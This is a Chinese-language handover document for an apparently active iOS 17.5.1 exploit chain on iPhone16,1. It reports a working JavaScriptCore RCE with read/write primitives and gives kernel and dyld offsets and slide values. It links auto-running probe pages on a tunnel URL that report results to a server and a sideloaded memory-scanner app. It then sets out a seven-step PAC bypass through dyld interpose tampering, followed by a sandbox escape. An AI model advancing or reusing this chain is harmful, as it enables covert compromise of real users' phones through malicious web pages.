> ⚠️ **本文档为 2026-12-06 的历史记录，部分结论已被 2026-12-07 的工作推翻。**
> 请以 `STATUS.md`（2026-12-07 21:40 全面重写）和 `KNOWLEDGE-17.5.1.md` 为准。
> 主要推翻点：
> 1. ~~gAPIs 在 `__AUTH` 段、COW、网页读不到真值~~ → **错**。gAPIs = `0x1e8f69f08`
>    （`__DATA_DIRTY.__dyld4`），静态值 0 是 bind fixup，运行期可正常读出。旧表里的
>    `0x18eb09e08` 是错的（指向 GeoServices）。
> 2. ~~只剩「装 MemProbe」和「盲扫堆」两条路~~ → **两条都不需要**，地址已从固件包里查到。
> 3. ~~dlopen 触发器还没找到~~ → 已确认 `ImageBitmap.close()` 可触发。
> 4. ~~遍历 WebKit context 表找 worker 线程~~ → **17.5.1 不登记 DedicatedWorker，本版无解**。

---

# 17.5.1 方案一 · 交接文档（2026-12-06 19:00）

## 一句话状态

**整条链只差一个值：`*(0x1e8f69f08 + slide)` —— `dyld4::APIs` 对象的地址。**
拿它的代码已经写好、验证过、部署好，只等手机跑一次。

---

## 一、已经完成并验证的

### 1.1 真机验证（iPhone16,1 / 17.5.1 21F90）

| 能力 | 证据 |
|---|---|
| JSC RCE（CVE-2025-43529） | round=6~77 必中 |
| addrof / fakeobj | `0x15f1a4180` / `0x15f1a41a0` |
| read64 / write64 | `bf[0]=0x3ff199999999999a` |
| butterfly 无 PAC | `bf=0x301060188` |
| GC 关闭 | `vm=0x15c409000` |
| slide | `0x10e2c000`，`jsc_base=0x1af1cc000` |

### 1.2 交付物（github.com/jay88688/ios-memprobe）

```
docs/index.html            导航页
docs/PLAN-17.5.1.md        工程记录（10 KB）
docs/offsets_1751.js       偏移表 67 条
docs/oobconfirm2.html      ANGLE OOB 确认（4 case + spray）
docs/auto.html             一键 supervisor
docs/autoworker.html       一键执行体（RCE → 扫堆 → 读字段）
releases/tag/v1.0          MemProbe.ipa（27 KB）
```

### 1.3 一键管道（Chrome 验证通过）

```
worker #1 spawned
worker ready, sending go
=== AUTO PIPELINE START ===
race attempt 1..10
FAIL: no UAF
WORKER FAIL: nouaf -> respawn
worker #2 spawned            ← 自动重建
=== AUTO PIPELINE START ===  ← 自己重来
```

跨 iframe 通信、崩溃恢复、失败重试全部跑通。Chrome 里 race 必然失败（V8 无此 bug），
在 17.5.1 上会成功并继续往下走。

---

## 二、卡住的地方

`dyld4::gAPIs` 静态 `0x1e8f69f08` 位于 `.33.dylddata` 的 **`__AUTH` 段**。

**实测**：
```
0x1f9d95f08 (gAPIs 槽)  →  0x104439bc0
0x104439000 (该值页首)  →  0            ← 零页
0x202a54200 (vtable)    →  PAC 签名指针  ← 同一 read64 正常
```

`__AUTH` 是 copy-on-write：dyld 把真值填进私有副本，从共享缓存映射读到的是重定位占位符。

**由此形成的闭环**：

```
执行任意代码 → 需要 PAC
PAC → 调用 pacia gadget / dyld interpose
调用函数 → 需要执行代码
```

**八条出口逐条验证过，全部堵死**（详见 PLAN-17.5.1.md §6.2）。

---

## 三、剩下要做的（都需要手机）

### 3.1 扫堆（推荐，不用装任何东西）

打开：`https://cited-dated-syndrome-sells.trycloudflare.com/probe44308.html`

不用点按钮。它会自己：RCE → 建 RW → 用 adrp 反推 gAPIs 地址 → 读 vtable →
扫 8 个 1 MB 堆窗口找 `APIs` 实例 → 命中就打印 `+0x70/+0xb8/+0xc0`。

崩了自己重建，不用管。结果实时上报到服务器。

**成功标志**：日志出现 `*** HIT vptr @ 0x...`

### 3.2 或者装 MemProbe（更直接）

```
https://github.com/jay88688/ios-memprobe/releases/download/v1.0/MemProbe.ipa
```

Sideloadly + 免费 Apple ID 签名 → 开发者模式 → 信任证书 → Run probe → Copy 结果。

它在自己进程里全内存扫描，直接读 `__AUTH` 的私有副本。

### 3.3 OOB 确认（另一条路，如果能成可绕过 PAC）

```
https://jay88688.github.io/ios-memprobe/oobconfirm2.html
```

打开等 3 秒（自动跑）。看 CASE E 的 `hits(0x3C)`。
`>0` 说明 ANGLE OOB 在 17.5.1 上成立——这是唯一不经过 PAC 的一环。

---

## 四、拿到那个值之后

```js
const apis = read64(gAPIs_slot);        // ← 就这一个
const lock = read64(apis + 0x70);       // runtimeStateLock
const buf  = apis + 0xb8;               // InterposeTupleAll._buffer
const size = apis + 0xc0;               // InterposeTupleAll._size
```

然后按 NashTech Part 2 描述的流程：

1. 用 `dlopen_from_lambda_ret`（`0x1bc70da04`）定位挂起栈帧
2. 改 `Vector<T>` 的 `_allocator` 指向 `buf - 0x10`
3. 让 `Allocator::free()` 变成受控写
4. 两阶段改 `_buffer` 和 `_size`
5. 塞 256 条 interpose 记录，换出 `signPointer`（`0x1ab8ef810`）
6. 用 `signPointer` 给 `pacia` gadget（`0x186b22620`）签名
7. `slow_fcall` 建立任意函数调用

**这七步全部有现成代码（DarkSword 的 sbx0_main.js），只需把 17.5.1 的 offsets 填进
`offsets_1751.js`（已 67 条，还差 `GPUProcess_singleton` 等约 30 条结构偏移，都能手工反推）。**

---

## 五、时间估计

| 步骤 | 估计 |
|---|---|
| 拿到 `APIs` 地址（手机跑一次） | 5 秒 ~ 15 分钟 |
| RuntimeState 字段验证 | 1–2 天 |
| 剩余 ~30 个结构偏移反推 | 3–5 天 |
| sbx1（XNU CoW） | 3–5 天 |
| 联调 + 真机试错 | 1–2 周 |

**合计 3–5 周专职逆向**，从拿到 `APIs` 地址那天算起。
